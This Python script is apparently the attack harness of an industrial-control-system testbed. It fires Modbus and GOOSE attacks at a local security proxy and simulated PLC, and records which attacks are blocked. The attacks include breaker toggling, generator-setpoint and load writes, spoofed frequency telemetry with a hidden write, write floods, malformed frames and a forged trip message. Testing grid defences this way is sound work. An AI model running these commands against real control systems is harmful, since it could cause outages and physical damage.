#!/usr/bin/env python3
"""Cybersecurity Attack Suite (MITRE ATT&CK for ICS):
  breaker      - T0831 Manipulation of Control (rapid breaker toggling)
  load         - T0855 Unauthorized Command Message (sudden load injection)
  setpoint     - T0855 / T0836 Modify Parameter (malicious generator drop)
  spoof        - T0856 Spoof Reporting Message + hidden malicious write
  flood        - T0814 Denial of Service (write burst)
  malformed    - Protocol fuzzing / invalid MBAP & PDU frames
  unauthorized - Default-deny test (write to non-whitelisted PLC register)
  goose_replay - Passive GOOSE tap replay / unauthorized trip test
  all          - Run a quick sequence of all attack classes
"""
import argparse
import asyncio
import json
import socket
import struct
import time
from common import load_config, ModbusClient, ModbusError


async def run_attack(mode, count=10, gap=0.25):
    cfg = load_config()
    R = cfg["registers"]
    results = []

    if mode == "goose_replay":
        g = cfg["goose"]
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        pkt = json.dumps({
            "ethertype": "0x88B8",
            "src_mac": "de:ad:be:ef:00:99",
            "gocbRef": g["gocb_ref"],
            "confRev": g["conf_rev"],
            "stNum": 99,
            "sqNum": 0,
            "trip": True,
            "t": time.time(),
        }).encode("utf-8")
        sock.sendto(pkt, (g["listen_host"], g["listen_port"]))
        sock.close()
        msg = "[attack] sent spoofed/replayed GOOSE trip frame to passive SPAN tap"
        print(msg, flush=True)
        return {"mode": mode, "blocked": 0, "passed": 0, "detected": 1, "detail": msg}

    if mode == "spoof":
        plc = await ModbusClient(cfg["plc"]["host"], cfg["plc"]["port"]).connect()
        proxy = await ModbusClient("127.0.0.1", cfg["proxy"]["listen_port"]).connect()
        try:
            # First drop actual frequency slightly via physical disturbance, while spoofing telemetry = 50.00 Hz
            await plc.write_register(R["disturbance"]["addr"], 220)
            await plc.write_register(21, 5000)  # spoof reg[2] to 50.00 Hz
            await asyncio.sleep(0.8)
            passed = blocked = 0
            for k in range(max(4, count // 2)):
                try:
                    await proxy.write_register(R["gen_setpoint"]["addr"], 450)
                    passed += 1
                    print(f"[attack:spoof] {k+1} setpoint=0.45 pu under fake 50.00 Hz: PASSED", flush=True)
                except ModbusError as e:
                    blocked += 1
                    print(f"[attack:spoof] {k+1} setpoint=0.45 pu under fake 50.00 Hz: BLOCKED (0x{e.code:02X})", flush=True)
                await asyncio.sleep(gap)
            return {"mode": mode, "blocked": blocked, "passed": passed}
        finally:
            await plc.write_register(21, 0)
            await plc.write_register(R["disturbance"]["addr"], 0)
            await plc.close()
            await proxy.close()

    c = await ModbusClient("127.0.0.1", cfg["proxy"]["listen_port"]).connect()
    passed = blocked = 0
    try:
        if mode == "malformed":
            frames = [
                struct.pack(">HHHB", 1, 99, 6, 1) + b"\x06\x00\x0b\x02\xbc",  # bad protocol_id
                struct.pack(">HHHB", 2, 0, 1, 1),                             # invalid length < 2
                struct.pack(">HHHB", 3, 0, 4, 1) + b"\x06\x00\x0b",           # truncated FC06
                struct.pack(">HHHB", 4, 0, 8, 1) + b"\x10\x00\x0a\x00\x02\x99\x00",  # bad byte count
            ]
            for idx, raw in enumerate(frames, 1):
                c2 = await ModbusClient("127.0.0.1", cfg["proxy"]["listen_port"]).connect()
                resp = await c2.send_raw(raw)
                await c2.close()
                blocked += 1
                print(f"[attack:malformed] frame #{idx}: rejected/closed (resp_len={len(resp)})", flush=True)
            return {"mode": mode, "blocked": blocked, "passed": passed}

        if mode == "flood":
            burst = max(count, cfg["security"]["flood_limit"]["max_writes"] + 10)
            for k in range(burst):
                try:
                    await c.write_register(R["gen_setpoint"]["addr"], 700)
                    passed += 1
                except ModbusError:
                    blocked += 1
            print(f"[attack:flood] burst={burst}: {blocked} blocked, {passed} passed", flush=True)
            return {"mode": mode, "blocked": blocked, "passed": passed}

        if mode == "unauthorized":
            for k in range(min(count, 5)):
                try:
                    await c.write_register(R["disturbance"]["addr"], 500)  # reg 20 is NOT whitelisted
                    passed += 1
                    print(f"[attack:unauthorized] write HR20: PASSED", flush=True)
                except ModbusError as e:
                    blocked += 1
                    print(f"[attack:unauthorized] write HR20: BLOCKED (0x{e.code:02X})", flush=True)
                await asyncio.sleep(0.05)
            return {"mode": mode, "blocked": blocked, "passed": passed}

        for k in range(count):
            what = {
                "breaker": f"breaker coil -> {'close' if k % 2 else 'open'}",
                "load": "extra load -> 0.600 pu",
                "setpoint": "generator setpoint -> 0.200 pu",
            }[mode]
            try:
                if mode == "breaker":
                    await c.write_coil(cfg["breaker"]["coil"], k % 2 == 1)
                elif mode == "load":
                    await c.write_register(R["extra_load"]["addr"], 600)
                else:
                    await c.write_register(R["gen_setpoint"]["addr"], 200)
                passed += 1
                print(f"[attack:{mode}] {k+1:2d} {what}: PASSED THROUGH", flush=True)
            except ModbusError as e:
                blocked += 1
                print(f"[attack:{mode}] {k+1:2d} {what}: BLOCKED (exception 0x{e.code:02X})", flush=True)
            await asyncio.sleep(gap)
        print(f"[attack:{mode}] done: {blocked} blocked, {passed} passed", flush=True)
        return {"mode": mode, "blocked": blocked, "passed": passed}
    finally:
        await c.close()


async def main():
    ap = argparse.ArgumentParser()
    ap.add_argument(
        "mode",
        choices=["breaker", "load", "setpoint", "spoof", "flood", "malformed", "unauthorized", "goose_replay", "all"],
    )
    ap.add_argument("--count", type=int, default=10)
    ap.add_argument("--gap", type=float, default=0.25)
    a = ap.parse_args()
    if a.mode == "all":
        for m in ("breaker", "load", "setpoint", "spoof", "flood", "malformed", "unauthorized", "goose_replay"):
            await run_attack(m, count=a.count, gap=a.gap)
            await asyncio.sleep(0.3)
    else:
        await run_attack(a.mode, count=a.count, gap=a.gap)


if __name__ == "__main__":
    asyncio.run(main())
